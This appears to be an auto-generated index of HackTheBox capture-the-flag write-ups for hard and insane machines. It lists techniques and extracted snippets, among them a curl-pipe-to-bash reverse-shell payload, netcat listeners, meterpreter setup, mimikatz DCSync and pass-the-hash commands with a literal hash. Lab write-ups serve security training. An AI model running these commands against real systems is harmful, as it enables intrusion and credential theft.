- Source : `achines/hard/README.md` — https://threatninja.net/hack-the-box-napper-machine-walkthrough-hard-difficulty/
- Techniques indexées : Naplistener Malware Analysis, .NET Reversing, Elasticsearch
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `As a result, let’s enumerate the vhost by using the gobuster but nothing appears on the output`
  - `Once we have successfully compiled the file, let’s encode it with the base64 command`
  - `We can copy-paste the base64 command and we also need to URL decode which it should trigger the reverse shell connection`
  - `The file should be transferred to the Python server`
  - `As a result, let’s start our chisel client on the victim’s machine`

## Oouch
- Source : `achines/hard/README.md` — https://snowscan.io/htb-writeup-oouch/
- Techniques indexées : OAuth2 CSRF, D-Bus Exploitation, uwsgi Exploitation
  - `variable and exploit a command injection vulnerability in the script calling iptables.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-02 15:58 EST`
  - `Now that we can add applications, we can exploit the redirect_uri and use the XSS again to steal the administrator’s sessionid cookie.`
  - `The python SimpleHTTPServer module doesn’t display the headers by default so we’ll just use Wireshark to see the Cookie HTTP header.`
  - `qtc@aeb4525789d8:/tmp$ python /tmp/exploit.py /contact`
  - `root@kali:~/htb/ouch# nmap -p- <IP>`
  - `Nmap scan report for oouch.htb (<IP>)`
  - `22/tcp open ssh`

## Pirate
- Source : `achines/hard/README.md` — https://4nuxd.one/writeups/pirate-hackthebox-walkthrough
- Techniques indexées : Enumerate Pre-Windows 2000 accounts (password == lowercase truncated machine name), read gMSA password, Ligolo-ng tunnel, PetitPotam coerce + relay to LDAPS, write RBCD on WEB01$, WriteSPN + S4U2Proxy altservice for Administrator on DC01
  - `wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.3/ligolo-ng_agent_0.8.3_windows_amd64.zip`
  - `wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.3/ligolo-ng_proxy_0.8.3_linux_amd64.tar.gz`
  - `SPN Injection + Constrained Delegation Abuse`
  - `faketime "2026-03-01 06:29:04" impacket-getTGT 'PIRATE.HTB/MS01$:ms01'`
  - `sudo ip tuntap add user $(whoami) mode tun ligolo`
  - `sudo ip link set ligolo up`
  - `sudo ip route add <IP>/24 dev ligolo`
  - `sudo ip addr add <IP>/24 dev ligolo`

## Reel
- Source : `achines/hard/README.md` — https://www.hackingarticles.in/reel-hackthebox-walkthrough/
- Techniques indexées : Phishing via SMTP, AppLocker Bypass, AD ACL Abuse
  - `nmap -sV -sC <IP>`
  - `exiftool "Windows Event Forwarding.docx"`
  - `As per the exploit usage the script requires a`
  - `to be hosted at a server so that the exploit can use the .hta file to generate a .rtf file.`
  - `Now the exploit can be used with the following command to generate the .rtf file:`
  - `at port 443 as mentioned in our msfvenom payload.`
  - `. The following command can be used to deserialize the`
  - `user is obtained now, we can use ssh to login as Tom user.`

## Reel HackTheBox | Detailed Writeup
- Source : `achines/hard/README.md` — https://medium.com/@0xleksa/reel-hackthebox-detailed-writeup-2e08ce366881
- Techniques indexées : Phishing via SMTP, AppLocker Bypass, AD ACL Abuse
  - `python2 cve-2017-0199_toolkit.py -M gen -w exploit.rtf -u http://<IP>/exploit.hta -t RTF -x 0`
  - `Starting Nmap 7.93 ( https:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 7.6 (protocol 2.0)`
  - `445/tcp open microsoft-ds Windows Server 2012 R2 Standard 9600 microsoft-ds (workgroup: HTB)`
  - `Nmap done: 1 IP address (1 host up) scanned in 233.22 seconds`
  - `Doing exiftool on these files, as you should always do on images/documents while doing AD, we have an email/username:`
  - `### Generating The Payload:`

## Retire
- Source : `achines/hard/README.md` — https://ippsec.rocks/?#
- Techniques indexées : Active Directory, Kerberos Delegation Abuse

## Sizzle
- Source : `achines/hard/README.md` — https://snowscan.io/htb-writeup-sizzle/
- Techniques indexées : ADCS, SCF File Attack, Kerberoasting, CLM/AppLocker Bypass
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-15 16:23 EST`
  - `putting file @pwn.scf as \users\public\@pwn.scf (1.0 kb/s) (average 0.9 kb/s)`
  - `We can bypass this by using PowerShell version 2 and we can use PowerView to find an account with an SPN that we will use to Kerberoast:`
  - `Now we’re able to kerberoast and get the hash for`
  - `# ~/JohnTheRipper/run/john -w=/usr/share/wordlists/rockyou.txt --fork=4 hash.txt`
  - `mimikatz # lsadump::dcsync /user:administrator`
  - `Now that we have the administrator NTLM hash, we can log in with pass-the-hash to the server and grab the final flag:`
  - `# /usr/share/doc/python-impacket/examples/wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:f6b7160bfc91823792e0ac3a162c9267 administrator@<IP>`

## Sizzle
- Source : `achines/hard/README.md` — https://0xrick.github.io/hack-the-box/sizzle/
- Techniques indexées : ADCS, SCF File Attack, Kerberoasting, CLM/AppLocker Bypass
  - `# Nmap 7.70 scan initiated Fri May 31 19:41:35 2019 as: nmap -sV -sT -sC -o nmapinitial sizzle.htb`
  - `# Nmap 7.70 scan initiated Fri May 31 20:22:10 2019 as: nmap -p- -T5 -vvv -o nmapfull --max-retries 1 sizzle.htb`
  - `# Nmap 7.70 scan initiated Fri May 31 20:27:46 2019 as: nmap -p 5985,5986 -sV -sT -sC -o nmapwinrm sizzle.htb`
  - `smbclient //sizzle.htb/C$ -U "Administrator" --pw-nt-hash f6b7160bfc91823792e0ac3a162c9267`
  - `nmap -sV -sT -sC sizzle.htb`
  - `Nmap scan report for sizzle.htb (<IP>)`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Snoopy
- Source : `achines/hard/README.md` — https://threatninja.net/hack-the-box-snoopy-machine-walkthrough-hard-difficulty/
- Techniques indexées : DNS Zone Transfer, Bind9 CVE, SSH MitM via DNS Hijack
  - `CVE-2023-20052`
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `tcp open ssh OpenSSH`
  - `Therefore, let’s download the file using the curl command.`
  - `Python SMTP server`

## Tally
- Source : `achines/hard/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-tally-walkthrough/
- Techniques indexées : SharePoint Enumeration, KeePass, SQL Server xp_cmdshell, Rotten Potato
  - `to download a python script that extracts a HashCat/john crackable hash from KeePass 1.x/2.X databases.`
  - `msf exploit(multi/script/web_delivery) > set payload windows/meterpreter/reverse_tcp`
  - `msf exploit(multi/script/web_delivery) > exploit`
  - `If we talk related to impersonate token then you can see currently there is no token available.`
  - `git clone https://github.com/foxglovesec/RottenPotato.git`
  - `nmap -A <IP>`
  - `When you explore the target IP through the browser, the browser will redirect you to a SharePoint page as shown below, which nmap also declared in the above image.`
  - `python keepass2john.py tim.kdbx > tim`

## Travel
- Source : `achines/hard/README.md` — https://chr0x6eos.github.io/2020/09/12/htb-Travel.html
- Techniques indexées : Memcached Poisoning, SSRF, LDAP Admin Abuse
  - `function is a simple blacklist of certain strings to prevent LFI, command-injection and SSRF.`
  - `In order to privesc to user, we find a WordPress backup with the hashed password of the user account. Cracking the hash we can login using SSH and read user.txt.`
  - `root@darkness:~/git# python3 GitDump/git-dump.py http://blog-dev.travel.htb`
  - `to protect from command-injection and finally executes curl with the url as a parameter. The output of the curl is returned.`
  - `root@darkness:~/git# git checkout`
  - `git clone https://github.com/WordPress/WordPress.git`
  - `When trying to access memcache without the gopher bypass we get the following error:`
  - `No if we instead use the gopher bypass, we do not get this error:`

## Travel
- Source : `achines/hard/README.md` — https://snowscan.io/htb-writeup-travel/
- Techniques indexées : Memcached Poisoning, SSRF, LDAP Admin Abuse
  - `So we’ll go back to Gopherus with the PHP payload and get the payload for the memcache injection.`
  - `snowscan@kali:~/htb/travel$ sudo nmap -sC -sV -p- <IP>`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-19 20:14 EDT`
  - `snowscan@kali:~/htb/travel/tmp$ ~/tools/git-dumper/git-dumper.py http://blog-dev.travel.htb .`
  - `* `git clone https://github.com/WordPress/WordPress.git``
  - `We’re ready to test on the actual server, we’ll use the same payload and send it with Burp. We do need to change the 127.0.0.1 to 0 to avoid getting caught by the filter.`
  - `sudo ssh -L 389:<IP>:389 lynik-admin@<IP>`
  - `Now we can SSH to the server using RSA authentication then use the sudo command with the`

## Vessel
- Source : `achines/hard/README.md` — https://threatninja.net/hack-the-box-vessel-machine-walkthrough-hard-difficulty/
- Techniques indexées : PyInstaller Reversing, Node.js Regex ReDoS, PDF Exploitation
  - `We can run the python script that is shown above, and the script shows the system appears to be vulnerable to the exploit.`
  - `After removing the checking syntax from the python script, the script is giving us a URL that we can call back using curl or browsing on the internet.`
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `As a result, we are required to git dumper to retrieve the information we needed.`
  - `Analyze the git data`
  - `Let’s try dumping the git data into our attacker’s machine`
  - `Let’s see the log for the git and i notice Ethan is one of the authors that might be one of the users inside the machine.`
  - `Node.js SQL Injection`

## Visual
- Source : `achines/hard/README.md` — https://threatninja.net/hack-the-box-visual-machine-walkthrough-medium-difficulty/
- Techniques indexées : Gitea, MSBuild/Visual Studio Project RCE, FullPowers
  - `Once the git has been updated on our machine, we need to re-do the process of submitting our git repo on the website.`
  - `Finally, we managed to upload our git project on the website interface.`
  - `We need to upload the FullPowers and nc into our victim’s machine`
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `((Win64) OpenSSL`
  - `GIT Integration`

## Writer
- Source : `achines/hard/README.md` — https://www.hackingarticles.in/writer-hackthebox-walkthrough/
- Techniques indexées : SQL Injection, Postfix/SMTP Exploitation, apt PreInvoke
  - `Right away we tried logging in using SQL injection payload`
  - `hashcat -m 10000 hash rockyou.txt`
  - `And on our listener set up on port 5555, we see user john’s shell! We just wanted to get a more stable shell so we copied the private SSH key.`
  - `ssh -i key john@<IP>`
  - `Writer is a CTF Linux box with difficulty rated as “medium” on the HackTheBox platform. The machine covers SQL injection vulnerability and privilege escalation using SMTP.`
  - `Detecting SQL injection on the login page`
  - `Exploiting UNION based SQLi to get essential information about python based webserver`
  - `Fetching internal files using SQL injection to compromise credentials of a user`

## 404 — Not found — LazyHackers
- Source : `achines/insane/README.md` — https://lazyhackers.in/posts/sorcery-htb-writeup-hackthebox-season-8
- Techniques indexées : Cypher injection in Neo4j-backed app, abuse passkey registration XSS to register attacker WebAuthn credential, exploit Kafka wire protocol for lateral, FreeIPA misconfig for root

## Absolute
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/absolute
- Techniques indexées : Image metadata username enum, AD Kerberos-only attack chain
  - `Ready. Set. PWN!`

## Anubis
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/anubis
- Techniques indexées : ADCS writable certificate template, Windows PKI abuse
  - `Ready. Set. PWN!`

## Bankrobber
- Source : `achines/insane/README.md` — https://snowscan.io/htb-writeup-bankrobber/
- Techniques indexées : XSS, CSRF, SQLi source leak, BOF
  - `Once we have the PIN, we exploit a buffer overflow to execute an arbitrary program and get a shell as root`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-21 15:01 EDT`
  - `This should be easy to exploit with sqlmap.`
  - `to start testing for injection points. As expected it quickly finds the injection point:`
  - `If I send a large string I can see there’s a buffer overflow present in the program since I no longer see the`
  - `There’s an SQL injection in the “Search users” function which we can use to dump the database and read files from the box`
  - `Using the XSS, we can turn it into an SSRF and get access to the “Backdoorchecker” page which is only accessible by the localhost`
  - `After getting the Backdoorchecker source code with the SQLi, we find a command injection vulnerability`

## Breaking the University: An Advanced HackTheBox Insane Walkthrough
- Source : `achines/insane/README.md` — https://medium.com/@shivam21/breaking-the-university-an-advanced-hackthebox-insane-walkthrough-cde0e1ebd8c2
- Techniques indexées : xhtml2pdf RCE (CVE-2023-33733), cert forgery, CVE-2023-36025, unconstrained delegation
  - `* `ffuf`, `gobuster`, `nikto`, `wappalyzer`, `Burp Suite``
  - `nmap -p- -sC -sV -T4 <IP>`
  - `* Capture request/response in Burp with screenshot (include timestamp)`
  - `### 4. Exploit Chain`
  - `* What vulnerability did you exploit?`
  - `* Did you craft a payload?`
  - `* Use Burp for requests`
  - `* Show your code (Python/Bash)`

## Cobblestone
- Source : `achines/insane/README.md` — https://manesec.github.io/2025/08/20/2025/57-hackthebox-Cobblestone-patch/
- Techniques indexées : Vhost fuzz reveals vote+deploy subdomains, second-order SQLi on vote with LOAD_FILE to read server files, stored XSS for admin, Twig SSTI for RCE, Cobbler XMLRPC CVE-2024-47533 for root

## Cobblestone
- Source : `achines/insane/README.md` — https://benheater.com/hackthebox-cobblestone/
- Techniques indexées : Vhost fuzz reveals vote+deploy subdomains, second-order SQLi on vote with LOAD_FILE to read server files, stored XSS for admin, Twig SSTI for RCE, Cobbler XMLRPC CVE-2024-47533 for root
  - `# Nmap 7.95 scan initiated Mon Aug 11 12:02:45 2025 as: /usr/lib/nmap/nmap -Pn -p- --min-rate 2000 -sC -sV -oN nmap-scan.txt <IP>`
  - `2025/08/15 16:00:01 CMD: UID=1001 PID=27465 | /bin/sh -c /home/john/skin_suggestion/bin/python3 /home/john/skin_suggestion.py >/dev/null 2>&1`
  - `python3 pwn.py -t 'http://127.0.0.1:25151' -l '<IP>' -p '443' --payload bash`
  - `sudo python3 -m http.server 80`
  - `sudo rlwrap nc -lnvp 443`
  - `payload='curl http://<IP>/rev.sh | bash'`
  - `john:x:1001:1001:,,,:/home/john:/bin/bash`
  - `john --wordlist=~/Pentest/WordLists/rockyou.txt --format=Raw-SHA256 --fork=4 hash`

## Cobblestone
- Source : `achines/insane/README.md` — https://nosecpwn.eu/cobblestone/en/
- Techniques indexées : Vhost fuzz reveals vote+deploy subdomains, second-order SQLi on vote with LOAD_FILE to read server files, stored XSS for admin, Twig SSTI for RCE, Cobbler XMLRPC CVE-2024-47533 for root

## Corporate
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/corporate
- Techniques indexées : CSP bypass XSS, cookie theft, Bitwarden PIN brute, Gitea LDAP
  - `Ready. Set. PWN!`

## CrossFitTwo
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/crossfittwo
- Techniques indexées : Unbound DNS poisoning, WebSocket injection, Yubikey
  - `Ready. Set. PWN!`

## CTF
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/ctf
- Techniques indexées : LDAP injection, OTP bypass, token manipulation
  - `Ready. Set. PWN!`

## DarkCorp
- Source : `achines/insane/README.md` — https://threatninja.net/hack-the-box-darkcorp-machine-walkthrough-insane-difficulity/
- Techniques indexées : RoundCube XSS + IDOR (CVE-2024-42009), AD multi-host chain
  - `# Nmap 7.94SVN scan initiated Sun Aug 17 03:07:38 2025 as: nmap -sC -sV -oA initial <IP>`
  - `Burp shows the contact form submission (POST) carrying the random key and payload, followed by a successful response.`
  - `The input is an SQL injection payload that closes the current query and injects a new one: it terminates the original statement, runs`
  - `Hash Cracking via hashcat`
  - `Since Hashcat managed to crack only one hash, we’ll therefore use CrackStation to attempt cracking the remaining two.`
  - `nmap -sC -sV -oN nmap_initial.txt <IP>`
  - `Nmap Output:`
  - `└──╼ $nmap -sC -sV -oA initial <IP>`

## Derailed
- Source : `achines/insane/README.md` — https://threatninja.net/hack-the-box-derailed-machine-walkthrough-insane-difficulty/
- Techniques indexées : Ruby on Rails XSS (username overflow), open() pipe injection
  - `As for the root flag, you need to exploit the vulnerability on openmediavault’s RPC which we can insert a SSH key for root access`
  - `# Nmap 7.92 scan initiated Tue Feb 21 07:37:12 2023 as: nmap -sC -sV -oA initial -Pn <IP>`
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Nmap scan report`
  - `tcp open ssh OpenSSH`
  - `# Nmap done at Tue Feb 21 07:37:46 2023 -- 1 IP address (1 host up) scanned in 34.79 seconds`
  - `Firstly, let’s inject the packet with the XSS method and need to encode the strings to character code.`
  - `Let’s just enter just a simple payload`

## Dyplesher
- Source : `achines/insane/README.md` — https://zweilosec.github.io/posts/dyplesher/
- Techniques indexées : Git repo creds, Minecraft plugin RCE, Wireshark sniffing

## Ethereal
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/ethereal
- Techniques indexées : DNS exfiltration, malicious .lnk files, cert-based AppLocker bypass
  - `Ready. Set. PWN!`

## Fatty
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/fatty
- Techniques indexées : Java thick client reversing, deserialization, classpath injection
  - `Ready. Set. PWN!`

## Fighter
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/fighter
- Techniques indexées : SQLi blacklist bypass, post-exploitation enumeration
  - `Ready. Set. PWN!`

## Fulcrum
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/fulcrum
- Techniques indexées : Multi-pivot (Linux/Windows), PowerShell, XXE
  - `Ready. Set. PWN!`

## Hack The Box :: Rope
- Source : `achines/insane/README.md` — https://medium.com/@noobintheshell/htb-rope-6e06c00f07b8
- Techniques indexées : Format string, BOF, canary bypass, ret2libc

## HackTheBox Rebound Write-Up — Insane!
- Source : `achines/insane/README.md` — https://arth0s.medium.com/hackthebox-rebound-write-up-insane-ab8eb3679bff
- Techniques indexées : RID cycling, AS-REP/Kerberoast, RemotePotato0 relay, RBCD, gMSA
  - `impacket-GetNPUsers -dc-ip <IP> -request 'rebound.htb/' -usersfile usernames.txt -format hashcat`
  - ``bloodhound-python` is my favourite, as it doesn’t require obtaining a shell or dropping files to disk.`
  - `bloodhound-python --zip -c All -u ldap_monitor -p '1GR8t@$$4u' -dc dc01.rebound.htb -d rebound.htb -ns <IP> --dns-timeout 30 --dns-tcp`
  - `sudo pipx install 'git+https:`
  - `With that out of the way, we can now upload and run our exploit with the following options:`
  - `This dumps a hash for the `tbrady` user, which we can then attempt to crack with Hashcat and mode `5600`:`
  - `We can see in Bloodhound some information about delegation when we check the `delegator$` account.`
  - `That means that we wouldn’t be able to abuse this just by requesting a ticket with `getST` from Impacket.`

## HackTheBox — Brainfuck (Difficulty-INSANE)
- Source : `achines/insane/README.md` — https://sparshjazz.medium.com/hackthebox-brainfuck-difficulty-insane-53f0fe650f5b
- Techniques indexées : WordPress plugin exploit, Vigenere cipher, LXD privesc
  - `I always start my recon with the same NMAP scan: nmap -n -v -sT -A <box IP>`
  - `> └─$ sudo nmap -n -v -sT -A <IP>`
  - `> PORT STATE SERVICE VERSION_**_22/tcp open ssh OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)_**_| ssh-hostkey:`
  - `**wpscan**I’m running wpscan to get a feel for the integrity of the WP site (i.e. whether or not there are vulnerable plugins/themes or maybe old backups stored somewhere).`
  - `SSH Access tells us that we can only use SSH keys instead of basic authentication, and that the key will be in the encrypted key thread.`
  - `Looking through the output it didn’t take long to find multiple privesc vectors. In linpeas.sh, a RED/YELLOW box has a 95% chance at being a viable privesc vector.`
  - `**NMAP output summarized for brevity***`
  - `The NMAP output indicates that this is a Linux box with several ports open:`

## HackTheBox: DarkCorp Writeup [INSANE]
- Source : `achines/insane/README.md` — https://medium.com/@rahulhoysala07/hackthebox-darkcorp-writeup-insane-b3c49b86be20
- Techniques indexées : RoundCube XSS + IDOR (CVE-2024-42009), AD multi-host chain
  - `We can proceed to setup the pivoting tool of your choice (in my case, Ligolo) and scan the internal network with nmap.`
  - `python3 gettgtpkinit.py -pfx-base64 <bas64-value> darkcorp.htb/web-01$ web-01.ccache`
  - `Now we can use NetExec to dump SAM hashes (or impacket-secretsdump, if you prefer):`
  - `We can collect more BloodHound data with John’s credentials and find out that he has a `GenericWrite` permission over Angela:`
  - `impacket-getTGT -hashes :957246c8137069bca672dc6aa0af7c7a -principalType NT_ENTERPRISE darkcorp.htb/angela.w.adm`
  - `All right, deep breath, buckle your seatbelts. Let’s start with an Nmap scan:`
  - `nmap -sC -sV -Pn <IP>`
  - `Starting Nmap 7.95 ( https:`

## Hathor
- Source : `achines/insane/README.md` — https://heartburn.dev/hack-the-box-walkthroughs-hathor/
- Techniques indexées : mojoPortal default creds, ASPX webshell, DLL hijacking 7zip
  - `files, it may be possible to upload a web shell in certain circumstances. I’ll start by just trying to upload a`
  - `header, along with all their previous passwords! From there, we’ll use the hash in combination with Impacket’s`
  - `Initial Nmap Scan`
  - `Aggressive Nmap Scan`
  - `aspx Upload Error`
  - `I’ll gently play about with it in Burp, modifying the filename to`
  - `is allowed. This is interesting, as the site allows you to extract files. Therefore, my first idea was to upload a zip file with a`
  - `as well, probably trying to prevent zip slip attacks. I’ll try to upload the classic InsomniaShell`

## Hercules
- Source : `achines/insane/README.md` — https://www.1337sheets.com/p/hack-the-box-season-nine-htb-hercules-writeup-insane-weekly-october-eighteenth
- Techniques indexées : LDAP injection (double URL-encoded), Kerberos-only DC, shadow credentials
  - `print(f"[i] Got token from cookie: {token[:10]}...")`
  - `- Fetches fresh token/cookie before EVERY POST request`
  - `LOGIN_PAGE = "/login" # GET page to retrieve token/cookie`
  - `# Simple regex to extract hidden input token`
  - `# Try to get token from cookie first`
  - `print(f"[i] Parsed token from HTML: {token[:10]}...")`
  - `Test a single username with fresh token/cookie for each request`
  - `Test a batch of usernames in parallel, each with its own fresh token/cookie`

## Hercules
- Source : `achines/insane/README.md` — https://cyb3rtr0nian.github.io/posts/hercules-htb/
- Techniques indexées : LDAP injection (double URL-encoded), Kerberos-only DC, shadow credentials
  - `LDAP Filter Injection payload:`
  - `john natalie.hash`
  - `With the NTLM hash recovered from the PKINIT authentication, we use NetExec to generate a TGT for`
  - `impacket-getTGT`
  - `impacket-getST`
  - `.ccache impacket-getST`
  - `LDAP Injection → Enumerate users + extract passwords from descriptions`
  - `Password Spray → Initial access as`

## Infiltrator
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/infiltrator
- Techniques indexées : AS-REP roasting, Output Messenger exploitation, BitLocker + NTDS.dit
  - `Ready. Set. PWN!`

## Jail
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/jail
- Techniques indexées : NFS, custom binary exploit, rvim escape
  - `Ready. Set. PWN!`

## Just a moment...
- Source : `achines/insane/README.md` — https://thecybersecguru.com/ctf-walkthroughs/mastering-cobblestone-beginners-guide-from-hackthebox/
- Techniques indexées : Vhost fuzz reveals vote+deploy subdomains, second-order SQLi on vote with LOAD_FILE to read server files, stored XSS for admin, Twig SSTI for RCE, Cobbler XMLRPC CVE-2024-47533 for root

## Minion
- Source : `achines/insane/README.md` — https://www.hackingarticles.in/hack-the-box-minion-walkthrough/
- Techniques indexées : ICMP exfiltration, PowerShell, IIS
  - `so let’s begin with nmap port enumeration.`
  - `nmap -sV -p- <IP> -–open`
  - `vulnerable to SSRF`
  - `We open it using SSRF and find a form that can be used to execute our commands.`
  - `We decode the NTLM hash using hashkiller.co.uk and find the password to be 1234test.`
  - `We mount the C$-Share using the credentials we found by cracking the hash.`

## Mischief
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/mischief
- Techniques indexées : SNMP enumeration, IPv6, command injection
  - `Ready. Set. PWN!`

## Mist
- Source : `achines/insane/README.md` — https://4xura.com/ctf/htb-writeup-mist/
- Techniques indexées : CMS path traversal, credential cracking, AD misconfigurations
  - `We then need to extract the hash from the previous output and prepares it in a clean format for Hashcat. Simply copy the hash part and paste in a plain TXT.`
  - `But before the RCE attack, we will need to login the Pluck CMS in advance. Therefore, we will need another LFI without authentication introduced on the`
  - `With the hash types identified, including SHA-512 and other variants like Whirlpool and SHA3-512, we can attempt to crack the hash using`
  - `After successfully upload the file, we can access the php payload with the URL in format introduced by Pluck:`
  - `We can first upload an msfvenom payload to the machine, and create a link in the shared folder`
  - `, hence heightening NTLM relay capabilities, as we may not succeed each time we use Petitpotam, PrinterBug, Responder.`
  - `LFI | Web Admin`
  - `RCE | Svc_web`

## MonitorsFour
- Source : `achines/insane/README.md` — https://0xdf.gitlab.io/2026/05/23/htb-monitorsfour.html
- Techniques indexées : PHP type juggling auth bypass on Cacti instance, exploit Cacti chain CVE for shell, abuse exposed Docker socket API for root container escape
  - `git clone https://github.com/TheCyberGeek/CVE-2025-24367-Cacti-PoC.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-05-19 20:21 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-05-15 20:26 UTC`
  - `curl http://monitorsfour.htb/user?token`
  - `If I’m using ctrl-u to URL-encode in Burp, Burp doesn’t encode newlines, so I’ll have to replace those with`
  - `usage: CVE-2025-24367 - Cacti Authenticated Graph Template RCE [-h] -u USER -p PASSWORD -i IP -l PORT -url URL [--proxy]`
  - `CVE-2025-24367 - Cacti Authenticated Graph Template RCE: error: the following arguments are required: -u/--user, -p/--password, -i/--ip, -l/--port, -url/--url`
  - `/usr/share/nmap/nmap-protocols`

## Multimaster
- Source : `achines/insane/README.md` — https://zweilosec.gitbook.io/htb-writeups/windows-machines/insane/multimaster
- Techniques indexées : Unicode SQLi WAF bypass, .NET reversing, AD exploitation
  - `hashcat -m 10800 -a 0 -o hash.cracked hash /usr/share/wordlists/rockyou.txt Possible algorithms: Keccak-384`
  - `verified that the hash was sha2-384 There were duplicates of each hash, only four unique;`
  - `Upload nc.exe, then start the service with`
  - `I started my enumeration with an nmap scan of`
  - `, which is a shortcut which tells nmap to scan all ports,`
  - `and runs a collection of nmap enumeration scripts against the target,`
  - `flag to stop nmap from sending ICMP probes. After that it proceeded normally.`
  - `Capturing the burp request to the`

## Nightmare
- Source : `achines/insane/README.md` — https://www.hackingarticles.in/hack-the-box-nightmare-walkthrough/
- Techniques indexées : Second-order SQLi, exploit modification
  - `Now as we are not able to get a shell using SSH, we tried to find sftp exploit and were able to find an exploit. You can download the exploit from`
  - `The Nmap output shows us that there are 2 ports open: 80(HTTP), 2222(SSH)`
  - `python sftp-exploit.py`
  - `So we exited the shell and ran the exploit as ftpuser. As soon as we run the exploit we get a root shell.`
  - `Network scanning (Nmap)`
  - `Checking for SQL injection vulnerability`
  - `Exploiting Second-Order Injection`
  - `Login through SSH`

## Oouch
- Source : `achines/insane/README.md` — https://hg8.sh/posts/oouch/
- Techniques indexées : OAuth CSRF chain, SSRF, DBus exploitation, uWSGI RCE
  - `Out of curiosity I sent various payload to the message box and quick noticed it’s vulnerable to SSRF:`
  - `qtc@oouch:~$ ssh -i ~/.ssh/id_rsa qtc@<IP>`
  - `First we need to download it on our machine, then transfer it to the box and finally send it to the docker container. To ease to exploit process we are also going to transfer our`
  - `qtc@oouch:/tmp/.hg8$ scp -i ~/.ssh/id_rsa nc qtc@<IP>:/tmp`
  - `qtc@oouch:/tmp/.hg8$ ssh -i ~/.ssh/id_rsa qtc@<IP>`
  - `(curl(args.mode.lower(), args.uwsgi_addr, payload,`
  - `Since we are using Python 3 let’s tweak the exploit a little to make it compatible:`
  - `So maybe if the message is not properly sanitized we can achieved remote code execution ? For example sending the following command injection payload:`

## Pterodactyl
- Source : `achines/insane/README.md` — https://0xdf.gitlab.io/2026/05/16/htb-pterodactyl.html
- Techniques indexées : Directory traversal in Pterodactyl panel reveals creds, abuse PEAR `pearcmd.php` LFI-to-RCE technique, escalate via PAM/Polkit chain for root
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-05-08 21:18 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-05-08 21:22 UTC`
  - `generic pearcmd.php LFI-to-RCE technique`
  - `The strategy is to write a webshell that I can then include in a second request to the LFI.`
  - `Basically this allows me to bypass protections that would have required a session from a physical keyboard rather than remote like SSH.`
  - `scp payload.img phileasfogg3@pterodactyl.htb:/tmp/payload.img`
  - `I’ll copy the exploit and from an SSH session as phileasfogg3, use`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Response
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/response
- Techniques indexées : Advanced SSRF, Socket.io exploitation, LDAP
  - `Ready. Set. PWN!`

## Sink
- Source : `achines/insane/README.md` — https://threatninja.net/hackthebox-sink-machine-walkthrough-insane-difficulty/
- Techniques indexées : HTTP request smuggling, AWS Secrets Manager, KMS
  - `We should be changing the admin’s cookie with our own cookie`
  - `aws --endpoint-url="http://127.0.0.1:4566/" secretsmanager get-secret-value --secret-id "arn:aws:secretsmanager:us-east-1:1234567890:<REDACTED> Support-HRbzR"`
  - `nmap -sC -sV <IP Address>`
  - `The nmap result can be seen above and two(2) port that open have caught my attention.`
  - `After doing some research on the internet, i found a website that can help with the exploit over`
  - `Reminder: Cwo= is written in base64 encode string where you need to unbase64 those with the button “`
  - `Let’s ssh into the machine with Marcus’ privileges and public key.`
  - `We found some interesting files on Marcus’ git profile`

## Sorcery
- Source : `achines/insane/README.md` — https://0xdf.gitlab.io/2026/04/25/htb-sorcery.html
- Techniques indexées : Cypher injection in Neo4j-backed app, abuse passkey registration XSS to register attacker WebAuthn credential, exploit Kafka wire protocol for lateral, FreeIPA misconfig for root
  - `Log in with your Docker ID or email address to push and pull images from Docker Hub. If you don't have a Docker ID, head over to https://hub.docker.com/ to create one.`
  - `git clone https://git.sorcery.htb/nicole_sullivan/infrastructure.git`
  - `1 git clone https://git.sorcery.htb/nicole_sullivan/infrastructure.git`
  - `, and both sets the token as a cookie and returns it in the JSON body. The cookie is created with`
  - `sudo -u rebecca_smith strace sudo -u rebecca_smith docker login`
  - `strings docker-credential-docker-auth |`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-15 05:02 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-15 05:03 UTC`

## Stacked
- Source : `achines/insane/README.md` — https://www.hackthebox.com/machines/stacked
- Techniques indexées : XSS, LocalStack/AWS exploitation, Lambda RCE
  - `Ready. Set. PWN!`

## 410 Deleted by author — Medium
